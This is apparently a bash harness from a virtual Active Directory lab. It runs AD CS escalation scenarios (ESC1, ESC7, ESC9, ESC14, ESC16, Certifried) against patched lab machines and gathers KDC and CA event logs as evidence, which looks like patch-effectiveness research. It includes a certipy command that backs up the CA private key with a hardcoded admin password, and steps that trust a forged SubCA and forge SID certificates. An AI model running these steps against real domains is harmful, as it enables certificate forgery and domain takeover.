#!/usr/bin/env bash
# 20-phase2.sh - patched-0707 phase: rows 5, 18, 26, 30, 32, 35.
# Assumes the branch is already restored/booted and health-checked.
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh
guard_branch patched-0707 "$DC01_NAME"
r3_push_ps
for f in 05-707.sh 18a-707.sh 18b-707.sh 26-707.sh 30-707.sh 32a-707.sh 32b-707.sh 35-707.sh forge_subca_leaf.py forge_root_leaf.py; do
  kput "$LAB/pfin/kali/$f" "$f"
done
kput "$LAB/w3e/esc14.py" esc14.py
push "$DC01_NAME" "$LAB/r3/ps/r3-25-dc-security-events.ps1"
push "$DC01_NAME" "$LAB/r3/ps/r3-26-certify-request.ps1"
push "$DC01_NAME" "$LAB/r3/ps/r3-27-ca-events.ps1"

# Preconditions: ESC9/ESC10/ESC14 ACEs on DC01 (idempotent), then SCBE=2.
log "W3E-10 preconditions"
gc2 "$DC01_NAME" 180000 "& 'C:\lab\W3E-10-dc01-attack-setup.ps1'" | tail -8
log "CA key backup for the forges"
kw "cd /tmp/pfin && certipy ca -u administrator@lab.local -p 'P@ssw0rd' -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ca LAB-CA01-CA -backup > ca-backup.txt 2>&1; ls -l LAB-CA01-CA.pfx >> ca-backup.txt"

# ---------------- Row 5: ESC1 patched items ----------------
OUT="$EVID/05-esc1"; mkdir -p "$OUT"
log "row 5: SCBE=2, requests, Schannel"
set_dc2 2 0x18 scbe2-row5
kw "bash /tmp/pfin/05-707.sh" 2>&1 | tee "$OUT/run.txt" | tail -12
log "row 5: Certify --sid as alice"
push "$DC01_NAME" "$LAB/r3/ps/r3-26-certify-request.ps1"
"$LAB/w3e/run-as-user.sh" "$CA01_NAME" "$LAB/r3/ps/r3-26-certify-request.ps1" > "$OUT/certify-win.txt" 2>&1 || true
pull "$CA01_NAME" 'C:\lab\r3\certify-17.txt' "$OUT/certify-17.txt"
pull "$CA01_NAME" 'C:\lab\r3\certify-17-console.txt' "$OUT/certify-17-console.txt"
log "row 5: KDC 39/40/41 and CA 4886/4887"
gc2 "$DC01_NAME" 300000 "& 'C:\lab\2C-20b-kdc-events-full.ps1' -WindowMinutes 10 -Tag 'row5' -EnableChannel" | tail -2
pull "$DC01_NAME" 'C:\lab\export\2C-kdc-row5.txt' "$OUT/kdc-row5.txt"
gc2 "$CA01_NAME" 180000 "& 'C:\lab\r3-27-ca-events.ps1' -Minutes 10 -Tag 'row5'" | tail -2
pull "$CA01_NAME" 'C:\lab\export\r3-ca-events-row5.xml' "$OUT/ca-events-row5.xml"
pull_kali_pfin "$OUT/kali"

# ---------------- Row 18: ESC7 on the patched pair ----------------
OUT="$EVID/18-esc7"; mkdir -p "$OUT"
log "row 18: ManageCA toggle on CA01, SCBE=2"
push "$CA01_NAME" "$LAB/toggles/esc7-manageca.ps1"
gc2 "$CA01_NAME" 180000 "& 'C:\lab\esc7-manageca.ps1' -On" | tail -6 | tee "$OUT/toggle-on.txt"
set_dc2 2 0x18 scbe2-row18
log "row 18: SubCA chain as alice"
kw "bash /tmp/pfin/18a-707.sh" 2>&1 | tee "$OUT/chain.txt" | tail -12
pull_kali_pfin "$OUT/kali"
log "row 18: trust the SubCA in the DC enterprise store"
kget subca.crt "$OUT/subca.crt"
cp "$OUT/subca.crt" "${LAB_BASE}/staging/subca.crt"
"$VBM" guestcontrol "$DC01_NAME" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" "${LAB_BASE_WIN}\\staging\\subca.crt" 'C:\lab\subca.crt' >/dev/null 2>&1
gc2 "$DC01_NAME" 180000 "certutil -addstore -enterprise NTAuth C:\lab\subca.crt; Restart-Service kdc; 'KDC=' + \$?" | tail -4 | tee "$OUT/trust.txt"
log "row 18: forged SID leaf and control at SCBE=2"
kw "bash /tmp/pfin/18b-707.sh" 2>&1 | tee "$OUT/auth.txt" | tail -14
pull_kali_pfin "$OUT/kali"
gc2 "$DC01_NAME" 300000 "& 'C:\lab\2C-20b-kdc-events-full.ps1' -WindowMinutes 15 -Tag 'row18' -EnableChannel" | tail -2
pull "$DC01_NAME" 'C:\lab\export\2C-kdc-row18.txt' "$OUT/kdc-row18.txt"
gc2 "$CA01_NAME" 180000 "& 'C:\lab\r3-27-ca-events.ps1' -Minutes 15 -Tag 'row18'" | tail -2
pull "$CA01_NAME" 'C:\lab\export\r3-ca-events-row18.xml' "$OUT/ca-events-row18.xml"
log "row 18: turn the CA toggle off"
gc2 "$CA01_NAME" 180000 "& 'C:\lab\esc7-manageca.ps1' -Off" | tail -4 | tee "$OUT/toggle-off.txt"

# ---------------- Row 26: ESC9 full-UPN on 707 ----------------
OUT="$EVID/26-esc9"; mkdir -p "$OUT"
push "$DC01_NAME" "$LAB/ps/W3E-10-dc01-attack-setup.ps1"
gc2 "$DC01_NAME" 180000 "& 'C:\lab\W3E-10-dc01-attack-setup.ps1'" | tail -6 | tee "$OUT/preconditions.txt"
for tag in absent 0 1 2; do
  log "row 26: SCBE=$tag"
  set_dc2 "$tag" 0x18 "scbe-$tag-row26"
  kw "bash /tmp/pfin/26-707.sh $tag" 2>&1 | tee "$OUT/run-$tag.txt" | tail -8
done
pull_kali_pfin "$OUT/kali"
gc2 "$DC01_NAME" 300000 "& 'C:\lab\2C-20b-kdc-events-full.ps1' -WindowMinutes 25 -Tag 'row26' -EnableChannel" | tail -2
pull "$DC01_NAME" 'C:\lab\export\2C-kdc-row26.txt' "$OUT/kdc-row26.txt"
gc2 "$CA01_NAME" 180000 "& 'C:\lab\r3-27-ca-events.ps1' -Minutes 25 -Tag 'row26'" | tail -2
pull "$CA01_NAME" 'C:\lab\export\r3-ca-events-row26.xml' "$OUT/ca-events-row26.xml"

# ---------------- Row 30: ESC14 matrix on 707 ----------------
OUT="$EVID/30-707"; mkdir -p "$OUT"
for tag in absent 2; do
  log "row 30: SCBE=$tag"
  set_dc2 "$tag" 0x18 "scbe-$tag-row30"
  kw "bash /tmp/pfin/30-707.sh $tag" 2>&1 | tee "$OUT/run-$tag.txt" | tail -18
done
pull_kali_pfin "$OUT/kali"

# ---------------- Row 32: ESC16 byte diff ----------------
OUT="$EVID/32-esc16"; mkdir -p "$OUT"
log "row 32: list on"
set_ca2 '' on "list-on-row32"
kw "bash /tmp/pfin/32a-707.sh" 2>&1 | tee "$OUT/req-on.txt" | tail -4
log "row 32: list off"
set_ca2 '' off "list-off-row32"
kw "bash /tmp/pfin/32b-707.sh" 2>&1 | tee "$OUT/req-off.txt" | tail -25
pull_kali_pfin "$OUT/kali"

# ---------------- Row 35: Certifried on 707 ----------------
OUT="$EVID/35-707"; mkdir -p "$OUT"
log "row 35: same path on 707"
set_dc2 2 0x18 scbe2-row35
kw "bash /tmp/pfin/35-707.sh" 2>&1 | tee "$OUT/run.txt" | tail -14
pull_kali_pfin "$OUT/kali"

log "PHASE2_DONE"
